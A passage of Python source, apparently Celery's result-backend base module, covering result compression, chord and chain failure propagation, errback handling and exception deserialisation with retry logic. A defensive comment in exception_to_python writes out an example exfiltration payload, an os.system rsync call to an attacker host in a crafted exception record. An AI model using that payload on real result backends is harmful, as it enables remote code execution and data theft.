"""Result backend base classes.

- :class:`BaseBackend` defines the interface.

- :class:`KeyValueStoreBackend` is a common base class
    using K/V semantics like _get and _put.
"""
import sys
import time
import warnings
from collections import deque, namedtuple
from contextvars import ContextVar
from datetime import timedelta
from functools import partial
from time import monotonic
from uuid import UUID

from billiard.einfo import ExceptionInfo
from kombu.compression import compress, decompress
from kombu.compression import encoders as compression_encoders
from kombu.compression import get_encoder as get_compression_encoder
from kombu.serialization import dumps, loads, prepare_accept_content
from kombu.serialization import registry as serializer_registry
from kombu.utils.encoding import bytes_to_str, ensure_bytes
from kombu.utils.url import maybe_sanitize_url
from kombu.utils.uuid import uuid

import celery.exceptions
from celery import chord, current_app, group, maybe_signature, states
from celery._state import get_current_task
from celery.app.task import Context
from celery.canvas import _chain
from celery.exceptions import (BackendGetMetaError, BackendStoreError, ChordError, ImproperlyConfigured,
                               NotRegistered, SecurityError, TaskRevokedError, TimeoutError)
from celery.result import GroupResult, ResultBase, ResultSet, allow_join_result, result_from_tuple
from celery.utils.collections import BufferMap
from celery.utils.functional import LRUCache, arity_greater, maybe_list
from celery.utils.log import get_logger
from celery.utils.serialization import (create_exception_cls, ensure_serializable, get_pickleable_exception,
                                        get_pickled_exception, raise_with_context)
from celery.utils.time import get_exponential_backoff_interval

__all__ = ('BaseBackend', 'KeyValueStoreBackend', 'DisabledBackend')

EXCEPTION_ABLE_CODECS = frozenset({'pickle'})

#: Marker prepended to compressed result payloads.
#:
#: Unlike a task message, a stored result has nowhere to keep the
#: ``compression`` header that Kombu uses to tell a consumer how a body was
#: compressed, because backends store the payload as a single opaque value.
#: The compression type therefore travels in-band, in front of the compressed
#: body: ``MAGIC + content-type + b'\0' + body``.
#:
#: The leading NUL byte cannot start the output of any serializer Celery
#: ships with (JSON and YAML are text, pickle starts with an opcode, and
#: msgpack encodes a mapping with a byte in the ``0x80``-``0xdf`` range), so a
#: payload written before compression was turned on is never mistaken for a
#: compressed one.
COMPRESSED_PAYLOAD_MAGIC = b'\x00celery-compressed\x00'

logger = get_logger(__name__)

#: How long :meth:`Backend.store_result` keeps retrying an error that is safe
#: to retry: a ``(timeout, limits)`` tuple, or :const:`None` to raise at
#: once. ``limits`` has a ``(not_after, fired_by)`` pair of
#: :func:`time.monotonic` times for each time limit of the task, in the order
#: they fire: a store gives up by the ``not_after`` of the next limit to
#: fire. The worker sets it while it stores a task's state (see
#: :func:`celery.app.trace.build_tracer`), so stores made from the worker's
#: main process, or from the task body, still fail fast.
_store_retry = ContextVar('store_retry', default=None)

#: The longest sleep between tries while :data:`_store_retry` is set, so a
#: store goes through soon after the backend is back.
_STORE_RETRY_MAX_SLEEP = 1.0

MESSAGE_BUFFER_MAX = 8192

pending_results_t = namedtuple('pending_results_t', (
    'concrete', 'weak',
))

E_NO_BACKEND = """
No result backend is configured.
Please see the documentation for more information.
"""

E_CHORD_NO_BACKEND = """
Starting chords requires a result backend to be configured.

Note that a group chained with a task is also upgraded to be a chord,
as this pattern requires synchronization.

Result backends that supports chords: Redis, Database, Memcached, and more.
"""

E_UNKNOWN_COMPRESSION = """\
Unknown compression method {0!r} configured in result_compression.
Available methods are: {1}.
"""

W_COMPRESSION_UNSUPPORTED = """\
The {0} result backend cannot store compressed payloads, so the
result_compression setting is ignored and results are stored uncompressed.
"""

W_FAILURE_EXPIRES_UNSUPPORTED = """\
The {0} result backend does not support result_failure_expires, so failed
results expire like any other result.
"""


def compress_payload(payload, compression):
    """Compress an encoded result payload.

    The returned payload describes its own compression method, so
    :func:`decompress_payload` can undo this without being told which
    method was used.

    Arguments:
        payload (AnyStr): An encoded result payload.
        compression (str): Name of a method in the Kombu compression
            registry, for example ``'gzip'``.
    """
    body, content_type = compress(payload, compression)
    return b''.join([
        COMPRESSED_PAYLOAD_MAGIC, content_type.encode('utf-8'), b'\x00', body,
    ])


def decompress_payload(payload):
    """Decompress a payload written by :func:`compress_payload`.

    Payloads that don't carry the marker are returned as they are, so
    results stored before compression was enabled are still readable, and
    payloads that do carry it are decompressed even when the reader has no
    compression of its own configured.
    """
    if isinstance(payload, memoryview):
        payload = payload.tobytes()
    if not isinstance(payload, (bytes, bytearray)):
        return payload
    if not payload.startswith(COMPRESSED_PAYLOAD_MAGIC):
        return payload
    content_type, _, body = payload[
        len(COMPRESSED_PAYLOAD_MAGIC):].partition(b'\x00')
    return decompress(body, content_type.decode('utf-8'))


def unpickle_backend(cls, args, kwargs):
    """Return an unpickled backend."""
    return cls(*args, app=current_app._get_current_object(), **kwargs)


def _create_chord_error_with_cause(message, original_exc=None) -> ChordError:
    """Create a ChordError preserving the original exception as __cause__.

    This helper reduces code duplication across the codebase when creating
    ChordError instances that need to preserve the original exception.
    """
    chord_error = ChordError(message)
    if isinstance(original_exc, Exception):
        chord_error.__cause__ = original_exc
    return chord_error


def _create_fake_task_request(task_id, errbacks=None, task_name='unknown', **extra) -> Context:
    """Create a fake task request context for error callbacks.

    This helper reduces code duplication when creating fake request contexts
    for error callback handling.
    """
    return Context({
        "id": task_id,
        "errbacks": errbacks or [],
        "delivery_info": dict(),
        "task": task_name,
        **extra
    })


def _chord_parts(sig, app):
    """Yield the signatures in ``sig`` that return their result to a chord.

    A chain returns the result of its last task, a chord that of its body,
    and each task of a group its own. Freezing gives each of them the
    ``chord`` option of the chord it returns to.
    """
    sig = maybe_signature(sig, app=app)
    if isinstance(sig, _chain):
        if sig.tasks:
            yield from _chord_parts(sig.tasks[-1], app)
    elif isinstance(sig, chord):
        if sig.body is not None:
            yield from _chord_parts(sig.body, app)
    elif isinstance(sig, group):
        for task in sig.tasks:
            yield from _chord_parts(task, app)
    else:
        yield sig


def _return_failed_chord_part(backend, callback, exc, *, wrappers=()):
    """Report a callback that failed before dispatch to its enclosing chord.

    Each task in it that would have returned a part to that chord fails as
    it would have when it ran: its failure is stored, as the chord joins
    the results of its parts, and then its part returns. The caller has
    stored the failure of the callback itself. Return whether a part was sent.
    """
    callback_id = callback.options.get("task_id")
    parts = [(part, part.options) for part in _chord_parts(callback, backend.app) if part.options.get("chord")]
    if not parts:
        # Task.replace() can leave the chord routing on a wrapper whose
        # result belongs to the body or the last task of the chain.
        for sig in (callback, *reversed(wrappers)):
            if sig.options.get("chord"):
                parts.append((callback, sig.options))
                break
    for part, options in parts:
        task_id = part.id
        request = _create_fake_task_request(
            task_id=task_id, task_name=part.task, chord=options["chord"],
            group=options.get("group_id"), group_index=options.get("group_index"),
        )
        if task_id != callback_id:
            backend.fail_from_current_stack(task_id, exc=exc)
        backend.on_chord_part_return(request, states.FAILURE, exc)
    return bool(parts)


def _result_errbacks(sig, app):
    """Return the signature owning the result and the errbacks linked to it.

    A chord's result is that of its body, which the chord's own errbacks
    are linked to when it runs. For a group, the errbacks of its tasks are
    collected along with its own; for a chain, only its own. The ids are
    those given by freezing.
    """
    sig = maybe_signature(sig, app=app)
    errbacks = []
    while isinstance(sig, chord) and sig.body is not None:
        errbacks.extend(maybe_list(sig.options.get("link_error")) or [])
        sig = maybe_signature(sig.body, app=app)
    errbacks.extend(maybe_list(sig.options.get("link_error")) or [])
    if isinstance(sig, group):
        for task in sig.tasks:
            errbacks.extend(_result_errbacks(task, app)[1])
    return sig, errbacks


class _nulldict(dict):
    def ignore(self, *a, **kw):
        pass

    __setitem__ = update = setdefault = ignore


def _is_request_ignore_result(request):
    if request is None:
        return False
    return request.ignore_result


class Backend:
    READY_STATES = states.READY_STATES
    UNREADY_STATES = states.UNREADY_STATES
    EXCEPTION_STATES = states.EXCEPTION_STATES

    TimeoutError = TimeoutError

    #: Time to sleep between polling each individual item
    #: in `ResultSet.iterate`. as opposed to the `interval`
    #: argument which is for each pass.
    subpolling_interval = None

    #: If true the backend must implement :meth:`get_many`.
    supports_native_join = False

    #: If true the backend must automatically expire results.
    #: The daily backend_cleanup periodic task won't be triggered
    #: in this case.
    supports_autoexpire = False

    #: Set to true if the backend is persistent by default.
    persistent = True

    #: If true the backend can store a result payload that has been
    #: compressed, which means storing and returning arbitrary bytes
    #: unchanged.  Backends that put the payload inside a JSON document, or
    #: that decode it to text on the way out, can't, and the
    #: :setting:`result_compression` setting is ignored for them.
    supports_result_compression = False

    #: If true the backend applies :setting:`result_failure_expires` to the
    #: results of failed tasks.
    supports_failure_expires = False

    retry_policy = {
        'max_retries': 20,
        'interval_start': 0,
        'interval_step': 1,
        'interval_max': 1,
    }

    def __init__(self, app,
                 serializer=None, max_cached_results=None, accept=None,
                 expires=None, expires_type=None, url=None, **kwargs):
        self.app = app
        conf = self.app.conf
        self.serializer = serializer or conf.result_serializer
        (self.content_type,
         self.content_encoding,
         self.encoder) = serializer_registry._encoders[self.serializer]
        self.compression = self.prepare_compression(
            conf.get('result_compression'))
        cmax = max_cached_results or conf.result_cache_max
        self._cache = _nulldict() if cmax == -1 else LRUCache(limit=cmax)

        self.expires = self.prepare_expires(expires, expires_type)

        # precedence: accept, conf.result_accept_content, conf.accept_content
        self.accept = conf.result_accept_content if accept is None else accept
        self.accept = conf.accept_content if self.accept is None else self.accept
        self.accept = prepare_accept_content(self.accept)

        if (conf.get('result_failure_expires') is not None
                and not self.supports_failure_expires):
            warnings.warn(
                W_FAILURE_EXPIRES_UNSUPPORTED.format(type(self).__name__),
                UserWarning,
            )

        self.always_retry = conf.get('result_backend_always_retry', False)
        self.max_sleep_between_retries_ms = conf.get('result_backend_max_sleep_between_retries_ms', 10000)
        self.base_sleep_between_retries_ms = conf.get('result_backend_base_sleep_between_retries_ms', 10)
        self.max_retries = conf.get('result_backend_max_retries', float("inf"))
        self.thread_safe = conf.get('result_backend_thread_safe', False)

        self._pending_results = pending_results_t({}, {})
        self._pending_messages = BufferMap(MESSAGE_BUFFER_MAX)
        self.url = url

    def as_uri(self, include_password=False):
        """Return the backend as an URI, sanitizing the password or not."""
        # when using maybe_sanitize_url(), "/" is added
        # we're stripping it for consistency
        if include_password:
            return self.url
        url = maybe_sanitize_url(self.url or '')
        return url[:-1] if url.endswith(':///') else url

    def mark_as_started(self, task_id, **meta):
        """Mark a task as started."""
        return self.store_result(task_id, meta, states.STARTED)

    def mark_as_done(self, task_id, result,
                     request=None, store_result=True, state=states.SUCCESS):
        """Mark task as successfully executed."""
        if (store_result and not _is_request_ignore_result(request)):
            self.store_result(task_id, result, state, request=request)
        if request and request.chord:
            self.on_chord_part_return(request, state, result)

    def mark_as_failure(self, task_id, exc,
                        traceback=None, request=None,
                        store_result=True, call_errbacks=True,
                        state=states.FAILURE):
        """Mark task as executed with failure."""
        if store_result:
            self.store_result(task_id, exc, state,
                              traceback=traceback, request=request)
        if request:
            # This task may be part of a chord
            if request.chord:
                self.on_chord_part_return(request, state, exc)
            # It might also have chained tasks which need to be propagated to,
            # this is most likely to be exclusive with being a direct part of a
            # chord but we'll handle both cases separately.
            self._fail_chain(getattr(request, 'chain', None), exc, traceback,
                             store_result=store_result, state=state)
            # And finally we'll fire any errbacks
            if call_errbacks and request.errbacks:
                self._call_task_errbacks(request, exc, traceback)

    def _fail_chain(self, chain, exc, traceback=None,
                    store_result=True, state=states.FAILURE):
        """Propagate a failure to the tasks chained after a failed one."""
        # a request's chain may be None or a non-iterable placeholder
        try:
            chain_data = iter(chain)
        except TypeError:
            chain_data = tuple()
        chain_elems = deque(chain_data)
        while chain_elems:
            chain_elem = chain_elems.popleft()
            # Reconstruct a `Context` object for the chained task which has
            # enough information for backends to work with
            chain_elem_ctx = Context(chain_elem)
            chain_elem_ctx.update(chain_elem_ctx.options)
            chain_elem_ctx.id = chain_elem_ctx.options.get('task_id')
            chain_elem_ctx.group = chain_elem_ctx.options.get('group_id')
            # Only check state for chord members to avoid requiring a result backend
            # for ordinary chains. The already_failed check is only used when
            # calling on_chord_part_return() for chord members below.
            already_failed = (
                'chord' in chain_elem_ctx.options and
                chain_elem_ctx.id is not None and
                self.get_state(chain_elem_ctx.id) in states.PROPAGATE_STATES
            )
            # If the state should be propagated, we'll do so for all
            # elements of the chain. This is only truly important so
            # that the last chain element which controls completion of
            # the chain itself is marked as completed to avoid stalls.
            #
            # Some chained elements may be complex signatures and have no
            # task ID of their own, so we skip them hoping that not
            # descending through them is OK. If the last chain element is
            # complex, we assume it must have been uplifted to a chord by
            # the canvas code and therefore the condition below will ensure
            # that we mark something as being complete as avoid stalling.
            if (
                store_result and state in states.PROPAGATE_STATES and
                chain_elem_ctx.id is not None
            ):
                self.store_result(
                    chain_elem_ctx.id, exc, state,
                    traceback=traceback, request=chain_elem_ctx,
                )
            # If the chain element is a member of a chord, we also need
            # to call `on_chord_part_return()` as well to avoid stalls.
            # An element that already failed has returned its part.
            if 'chord' in chain_elem_ctx.options and not already_failed:
                self.on_chord_part_return(chain_elem_ctx, state, exc)
            # A chord step completes only when its body does, so the
            # result that later steps and any enclosing chord wait on is
            # the chord body, not the chord's own id. Descend into it so
            # the failure reaches that result (see issue #9674).
            if getattr(chain_elem_ctx, 'subtask_type', None) == 'chord':
                chord_body = (chain_elem_ctx.kwargs or {}).get('body')
                if chord_body is not None:
                    chain_elems.append(chord_body)

    def _errback_arity_greater(self, errback, n):
        header = errback.type.__header__
        if not errback.immutable and (errback.args or errback.kwargs):
            try:
                # Only count remaining arguments; task_id precedes stored args
                # at invocation, although partial binds them from the left.
                return arity_greater(
                    partial(header, *errback.args, **errback.kwargs), n,
                )
            except (TypeError, ValueError):
                # Keep invalid calls isolated by the original classification.
                return arity_greater(header, n)
        return arity_greater(header, n)

    def _call_task_errbacks(self, request, exc, traceback):
        old_signature = []
        for errback in request.errbacks:
            errback = self.app.signature(errback)
            if not errback._app:
                # Ensure all signatures have an application
                errback._app = self.app
            try:
                if (
                        # Celery tasks type created with the @task decorator have
                        # the __header__ property, but Celery task created from
                        # Task class do not have this property.
                        # That's why we have to check if this property exists
                        # before checking is it partial function.
                        hasattr(errback.type, '__header__') and

                        # workaround to support tasks with bind=True executed as
                        # link errors. Otherwise, retries can't be used
                        not isinstance(errback.type.__header__, partial) and
                        # Classify the arguments still supplied by the failure,
                        # not arguments already stored on a mutable signature.
                        self._errback_arity_greater(errback, 1)
                ):
                    try:
                        errback(request, exc, traceback)
                    except Exception:
                        logger.exception(
                            'Errback %r raised an exception',
                            errback.name,
                        )
                else:
                    old_signature.append(errback)
            except NotRegistered:
                # Task may not be present in this worker.
                # We simply send it forward for another worker to consume.
                # If the task is not registered there, the worker will raise
                # NotRegistered.
                old_signature.append(errback)

        if old_signature:
            # Previously errback was called as a task so we still
            # need to do so if the errback only takes a single task_id arg.
            task_id = request.id
            root_id = request.root_id or task_id
            g = group(old_signature, app=self.app)
            if self.app.conf.task_always_eager or request.delivery_info.get('is_eager', False):
                g.apply(
                    (task_id,), parent_id=task_id, root_id=root_id
                )
            else:
                g.apply_async(
                    (task_id,), parent_id=task_id, root_id=root_id
                )

    def mark_as_revoked(self, task_id, reason='',
                        request=None, store_result=True, state=states.REVOKED):
        exc = TaskRevokedError(reason)
        if store_result:
            self.store_result(task_id, exc, state,
                              traceback=None, request=request)
        if request and request.chord:
            self.on_chord_part_return(request, state, exc)

    def mark_as_retry(self, task_id, exc, traceback=None,
                      request=None, store_result=True, state=states.RETRY):
        """Mark task as being retries.

        Note:
            Stores the current exception (if any).
        """
        return self.store_result(task_id, exc, state,
                                 traceback=traceback, request=request)

    def chord_error_from_stack(self, callback, exc=None):
        app = self.app
        if exc is None:
            exc = sys.exc_info()[1]

        # A chord returns its body's result, and a chain its last task's.
        # Keep the wrappers for their errbacks, continuations and chord routing.
        callback = maybe_signature(callback, app=app)
        wrappers = []
        while True:
            if isinstance(callback, chord) and callback.body is not None:
                result_callback = callback.body
            elif isinstance(callback, _chain) and callback.tasks:
                for task in reversed(callback.tasks):
                    result_callback = maybe_signature(task, app=app)
                    # Freezing can skip an empty step at the end of a chain.
                    if (isinstance(result_callback, (group, _chain)) and not result_callback.tasks
                            and result_callback.id != callback.id):
                        continue
                    break
                else:
                    break
            else:
                break
            wrappers.append(callback)
            callback = maybe_signature(result_callback, app=app)

        try:
            backend = app._tasks[callback.task].backend
        except KeyError:
            backend = self

        # Handle group callbacks specially to prevent hanging body tasks
        is_group = isinstance(callback, group)
        if is_group:
            group_options = {'wrappers': wrappers} if wrappers else {}
            exception_info = self._handle_group_chord_error(
                group_callback=callback, backend=backend, exc=exc, **group_options,
            )
        else:
            # Generate an ID if missing so the error can be stored.
            callback_id = callback.id
            if not callback_id:
                callback_id = callback.options['task_id'] = uuid()

            errbacks = []
            for sig in (*wrappers, callback):
                # link_error may hold a single signature (#10906).
                for errback in maybe_list(sig.options.get("link_error")) or []:
                    if errback not in errbacks:
                        errbacks.append(errback)

            # The body never ran, so new-style errbacks need a synthetic request.
            fake_request = _create_fake_task_request(task_id=callback_id, errbacks=errbacks, **callback)
            try:
                self._call_task_errbacks(fake_request, exc, None)
            except Exception as eb_exc:  # pylint: disable=broad-except
                exc = eb_exc
                exception_info = backend.fail_from_current_stack(callback_id, exc=exc)
            else:
                exception_info = backend.fail_from_current_stack(callback_id, exc=exc)

        for sig in (callback, *reversed(wrappers)):
            backend._fail_chain(sig.options.get("chain"), exc)
        if not is_group:
            _return_failed_chord_part(backend, callback, exc, wrappers=wrappers)
        return exception_info

    def _handle_group_chord_error(self, group_callback, backend, exc=None, *, wrappers=()):
        """Handle chord errors when the callback is a group.

        When a chord header fails and the body is a group, we need to:
        1. Revoke all pending tasks in the group body
        2. Mark them as failed with the chord error
        3. Call error callbacks for each task

        This prevents the group body tasks from hanging indefinitely (#8786)
        """

        # Extract original exception from ChordError if available
        if isinstance(exc, ChordError) and hasattr(exc, '__cause__') and exc.__cause__:
            original_exc = exc.__cause__
        else:
            original_exc = exc

        try:
            # Freeze the group to get the actual GroupResult with task IDs
            frozen_group = group_callback.freeze()

            if isinstance(frozen_group, GroupResult):
                # Store the failures before broadcasting the revoke, so the
                # revoke handler finds them and keeps them (see _revoke()).

                # Each task calls its own errbacks and those inherited from
                # the group and its wrappers, each one once.
                group_errbacks = [
                    errback for sig in (group_callback, *wrappers)
                    for errback in maybe_list(sig.options.get("link_error")) or []
                ]
                task_results = {
                    task.id: (task, errbacks)
                    for task, errbacks in (_result_errbacks(task, self.app) for task in group_callback.tasks)
                }

                # Handle each task in the group individually
                failed_parts = []
                for result in frozen_group.results:
                    try:
                        task, task_errbacks = task_results.get(result.id, (None, ()))
                        errbacks = []
                        for errback in (*task_errbacks, *group_errbacks):
                            if errback not in errbacks:
                                errbacks.append(errback)
                        # Create fake request for error callbacks
                        fake_request = _create_fake_task_request(
                            task_id=result.id,
                            errbacks=errbacks,
                            task_name=getattr(result, 'task', 'unknown')
                        )

                        # Call error callbacks for this task with original exception
                        try:
                            backend._call_task_errbacks(fake_request, original_exc, None)
                        except Exception:  # pylint: disable=broad-except
                            # continue on exception to be sure to iter to all the group tasks
                            pass

                        # Mark the individual task as failed with original exception
                        backend.fail_from_current_stack(result.id, exc=original_exc)
                        if task is not None:
                            failed_parts.append(task)

                    except Exception as task_exc:  # pylint: disable=broad-except
                        # Log error but continue with other tasks
                        logger.exception(
                            'Failed to handle chord error for task %s: %r',
                            getattr(result, 'id', 'unknown'), task_exc
                        )

                # Also mark the group itself as failed if it has an ID
                frozen_group_id = getattr(frozen_group, 'id', None)
                if frozen_group_id:
                    backend.mark_as_failure(frozen_group_id, original_exc)
                # The last part can trigger the outer chord to join its header.
                returned_part = False
                for part in failed_parts:
                    if _return_failed_chord_part(backend, part, original_exc):
                        returned_part = True
                if wrappers and not returned_part:
                    _return_failed_chord_part(backend, group_callback, original_exc, wrappers=wrappers)
                frozen_group.revoke()

            return None

        except Exception as cleanup_exc:  # pylint: disable=broad-except
            # Log the error and fall back to single task handling
            logger.exception(
                'Failed to handle group chord error, falling back to single task handling: %r',
                cleanup_exc
            )
            # Fallback to original error handling
            return backend.fail_from_current_stack(group_callback.id, exc=exc)

    def fail_from_current_stack(self, task_id, exc=None):
        type_, real_exc, tb = sys.exc_info()
        try:
            exc = real_exc if exc is None else exc
            exception_info = ExceptionInfo((type_, exc, tb))
            self.mark_as_failure(task_id, exc, exception_info.traceback)
            return exception_info
        finally:
            while tb is not None:
                try:
                    tb.tb_frame.clear()
                    tb.tb_frame.f_locals
                except RuntimeError:
                    # Ignore the exception raised if the frame is still executing.
                    pass
                tb = tb.tb_next

            del tb

    def prepare_exception(self, exc, serializer=None):
        """Prepare exception for serialization."""
        serializer = self.serializer if serializer is None else serializer
        if serializer in EXCEPTION_ABLE_CODECS:
            return get_pickleable_exception(exc)
        exctype = type(exc)
        return {'exc_type': getattr(exctype, '__qualname__', exctype.__name__),
                'exc_message': ensure_serializable(exc.args, self.encode),
                'exc_module': exctype.__module__}

    def exception_to_python(self, exc):
        """Convert serialized exception to Python exception."""
        if not exc:
            return None
        elif isinstance(exc, BaseException):
            if self.serializer in EXCEPTION_ABLE_CODECS:
                exc = get_pickled_exception(exc)
            return exc
        elif not isinstance(exc, dict):
            try:
                exc = dict(exc)
            except TypeError as e:
                raise TypeError(f"If the stored exception isn't an "
                                f"instance of "
                                f"BaseException, it must be a dictionary.\n"
                                f"Instead got: {exc}") from e

        exc_module = exc.get('exc_module')
        try:
            exc_type = exc['exc_type']
        except KeyError as e:
            raise ValueError("Exception information must include "
                             "the exception type") from e
        if exc_module is None:
            cls = create_exception_cls(
                exc_type, __name__)
        else:
            try:
                # Load module and find exception class in that
                cls = sys.modules[exc_module]
                # The type can contain qualified name with parent classes
                for name in exc_type.split('.'):
                    cls = getattr(cls, name)
            except (KeyError, AttributeError):
                cls = create_exception_cls(exc_type,
                                           celery.exceptions.__name__)
        exc_msg = exc.get('exc_message', '')

        # If the recreated exception type isn't indeed an exception,
        # this is a security issue. Without the condition below, an attacker
        # could exploit a stored command vulnerability to execute arbitrary
        # python code such as:
        # os.system("rsync /data attacker@192.168.56.100:~/data")
        # The attacker sets the task's result to a failure in the result
        # backend with the os as the module, the system function as the
        # exception type and the payload
        # rsync /data attacker@192.168.56.100:~/data
        # as the exception arguments like so:
        # {
        #   "exc_module": "os",
        #   "exc_type": "system",
        #   "exc_message": "rsync /data attacker@192.168.56.100:~/data"
        # }
        if not isinstance(cls, type) or not issubclass(cls, BaseException):
            fake_exc_type = exc_type if exc_module is None else f'{exc_module}.{exc_type}'
            raise SecurityError(
                f"Expected an exception class, got {fake_exc_type} with payload {exc_msg}")

        # XXX: Without verifying `cls` is actually an exception class,
        #      an attacker could execute arbitrary python code.
        #      cls could be anything, even eval().
        try:
            if isinstance(exc_msg, (tuple, list)):
                exc = cls(*exc_msg)
            else:
                exc = cls(exc_msg)
        except Exception as err:  # noqa
            exc = Exception(f'{cls}({exc_msg})')

        return exc

    def prepare_value(self, result):
        """Prepare value for storage."""
        if self.serializer != 'pickle' and isinstance(result, ResultBase):
            return result.as_tuple()
        return result

    def encode(self, data):
        _, _, payload = self._encode(data)
        if self.compression:
            payload = compress_payload(payload, self.compression)
        return payload

    def _encode(self, data):
        return dumps(data, serializer=self.serializer)

    def meta_from_decoded(self, meta):
        if meta['status'] in self.EXCEPTION_STATES:
            meta['result'] = self.exception_to_python(meta['result'])
        return meta

    def decode_result(self, payload):
        return self.meta_from_decoded(self.decode(payload))

    def decode(self, payload):
        if payload is None:
            return payload
        payload = payload or str(payload)
        # Driven by the payload itself rather than by ``self.compression`` so
        # that a result stays readable after the setting is turned off again,
        # and so that a reader that never had it turned on can still read a
        # result written by a worker that did.
        payload = decompress_payload(payload)
        return loads(payload,
                     content_type=self.content_type,
                     content_encoding=self.content_encoding,
                     accept=self.accept)

    def prepare_compression(self, compression):
        """Return the compression method to encode results with.

        Returns :const:`None` when results should be stored uncompressed,
        either because nothing was configured or because this backend can't
        hold a compressed payload.
        """
        if not compression:
            return None
        if not self.supports_result_compression:
            warnings.warn(
                W_COMPRESSION_UNSUPPORTED.format(type(self).__name__),
                UserWarning,
            )
            return None
        try:
            get_compression_encoder(compression)
        except KeyError as e:
            raise ImproperlyConfigured(E_UNKNOWN_COMPRESSION.format(
                compression,
                ', '.join(sorted(compression_encoders())))) from e
        return compression

    def prepare_expires(self, value, type=None):
        if value is None:
            value = self.app.conf.result_expires
        if isinstance(value, timedelta):
            value = value.total_seconds()
        if value is not None and type:
            return type(value)
        return value

    def prepare_persistent(self, enabled=None):
        if enabled is not None:
            return enabled
        persistent = self.app.conf.result_persistent
        return self.persistent if persistent is None else persistent

    def encode_result(self, result, state):
        if state in self.EXCEPTION_STATES and isinstance(result, BaseException):
            return self.prepare_exception(result)
        return self.prepare_value(result)

    def is_cached(self, task_id):
        return task_id in self._cache

    def _get_result_meta(self, result,
                         state, traceback, request, format_date=True,
                         encode=False):
        if state in self.READY_STATES:
            date_done = self.app.now()
            if format_date:
                date_done = date_done.isoformat()
        else:
            date_done = None

        meta = {
            'status': state,
            'result': result,
            'traceback': traceback,
            'children': self.current_task_children(request),
            'date_done': date_done,
        }

        if request and getattr(request, 'group', None):
            meta['group_id'] = request.group
        if request and getattr(request, 'parent_id', None):
            meta['parent_id'] = request.parent_id

        if self.app.conf.find_value_for_key('extended', 'result'):
            if request:
                request_meta = {
                    'name': getattr(request, 'task', None),
                    'args': getattr(request, 'args', None),
                    'kwargs': getattr(request, 'kwargs', None),
                    'worker': getattr(request, 'hostname', None),
                    'retries': getattr(request, 'retries', None),
                    'queue': request.delivery_info.get('routing_key')
                    if hasattr(request, 'delivery_info') and
                    request.delivery_info else None,
                }
                if getattr(request, 'stamps', None):
                    request_meta['stamped_headers'] = request.stamped_headers
                    request_meta.update({
                        k: v for k, v in request.stamps.items()
                        if k in (request.stamped_headers or ())
                    })

                if encode:
                    # args and kwargs need to be encoded properly before saving
                    encode_needed_fields = {"args", "kwargs"}
                    for field in encode_needed_fields:
                        value = request_meta[field]
                        encoded_value = self.encode(value)
                        request_meta[field] = ensure_bytes(encoded_value)

                meta.update(request_meta)

        return meta

    def _sleep(self, amount):
        time.sleep(amount)

    def _ensure_retryable(self, func, *args, fallback_exc=None, fallback_msg=None, max_retries=None,
                          deadline=None, **kwargs):
        """Helper to execute a function with the backend's retry policy.

        Errors that are safe to retry are retried up to ``max_retries`` times
        with :setting:`result_backend_always_retry`, and, if ``deadline`` (a
        :func:`time.monotonic` time) is given, until that time too.
        """
        retries = 0
        limit = self.max_retries if max_retries is None else max_retries
        while True:
            try:
                return func(*args, **kwargs)
            except Exception as exc:
                if not self.exception_safe_to_retry(exc):
                    raise
                by_count = self.always_retry and retries < limit
                remaining = None if deadline is None else deadline - time.monotonic()
                if not by_count and not (remaining and remaining > 0):
                    if self.always_retry and fallback_exc:
                        raise_with_context(fallback_exc(fallback_msg))
                    raise
                retries += 1
                name = getattr(func, '__name__', repr(func))
                if deadline is None:
                    logger.warning(
                        'Failed operation %s. Retrying %s more times.',
                        name, limit - retries, exc_info=True)
                try:
                    self.on_backend_retryable_error(exc)
                except Exception:
                    logger.exception(
                        "on_backend_retryable_error hook failed; continuing retry loop",
                    )

                # get_exponential_backoff_interval computes integers
                # and time.sleep accept floats for sub second sleep
                sleep_amount = get_exponential_backoff_interval(
                    self.base_sleep_between_retries_ms, retries,
                    self.max_sleep_between_retries_ms, True) / 1000
                if deadline is not None:
                    if remaining > 0:
                        sleep_amount = min(sleep_amount, _STORE_RETRY_MAX_SLEEP, remaining)
                    logger.warning(
                        'Failed operation %s: %r. Retrying in %.2fs.',
                        name, exc, sleep_amount)
                self._sleep(sleep_amount)

    def store_result(self, task_id, result, state,
                     traceback=None, request=None, **kwargs):
        """Update task state and result.

        if always_retry_backend_operation is activated, in the event of a recoverable exception,
        then retry operation with an exponential backoff until a limit has been reached.
        """
        result = self.encode_result(result, state)

        deadline = None
        retry = _store_retry.get()
        if retry is not None:
            timeout, limits = retry
            now = time.monotonic()
            deadline = now + timeout
            for not_after, fired_by in limits:
                # A limit that fired was the soft one: the hard one, if
                # any, is the next to interrupt the task.
                if now < fired_by:
                    deadline = min(deadline, not_after)
                    break

        # Pass the values by position, as 5.6 did: backends outside Celery,
        # such as django-celery-results, name these parameters differently.
        self._ensure_retryable(
            self._store_result,
            task_id, result, state, traceback,
            fallback_exc=partial(BackendStoreError, task_id=task_id, state=state),
            fallback_msg="failed to store result on the backend",
            request=request,
            deadline=deadline,
            **kwargs
        )
        return result

    def forget(self, task_id):
        self._cache.pop(task_id, None)
        self._ensure_retryable(self._forget, task_id)

    def _forget(self, task_id):
        raise NotImplementedError('backend does not implement forget.')

    def get_state(self, task_id):
        """Get the state of a task."""
        return self.get_task_meta(task_id)['status']

    get_status = get_state  # XXX compat

    def get_traceback(self, task_id):
        """Get the traceback for a failed task."""
        return self.get_task_meta(task_id).get('traceback')

    def get_result(self, task_id):
        """Get the result of a task."""
        return self.get_task_meta(task_id).get('result')

    def get_children(self, task_id):
        """Get the list of subtasks sent by a task."""
        try:
            return self.get_task_meta(task_id)['children']
        except KeyError:
            pass

    def _ensure_not_eager(self):
        if self.app.conf.task_always_eager and not self.app.conf.task_store_eager_result:
            warnings.warn(
                "Results are not stored in backend and should not be retrieved when "
                "task_always_eager is enabled, unless task_store_eager_result is enabled.",
                RuntimeWarning,
                stacklevel=2,
            )

    def exception_safe_to_retry(self, exc):
        """Check if an exception is safe to retry.

        Backends have to overload this method with correct predicates dealing with their exceptions.

        By default no exception is safe to retry, it's up to backend implementation
        to define which exceptions are safe.
        """
        return False

    def _store_error_safe_to_retry(self, exc):
        """Check if a failed :meth:`store_result` is safe to retry.

        True if the error, or the error that a :exc:`BackendStoreError`
        was raised from, is safe to retry.
        """
        if isinstance(exc, BackendStoreError) and exc.__cause__ is not None:
            exc = exc.__cause__
        return self.exception_safe_to_retry(exc)

    def on_backend_retryable_error(self, exc):
        """Hook called before retrying a recoverable backend exception."""
        return None

    def get_task_meta(self, task_id, cache=True):
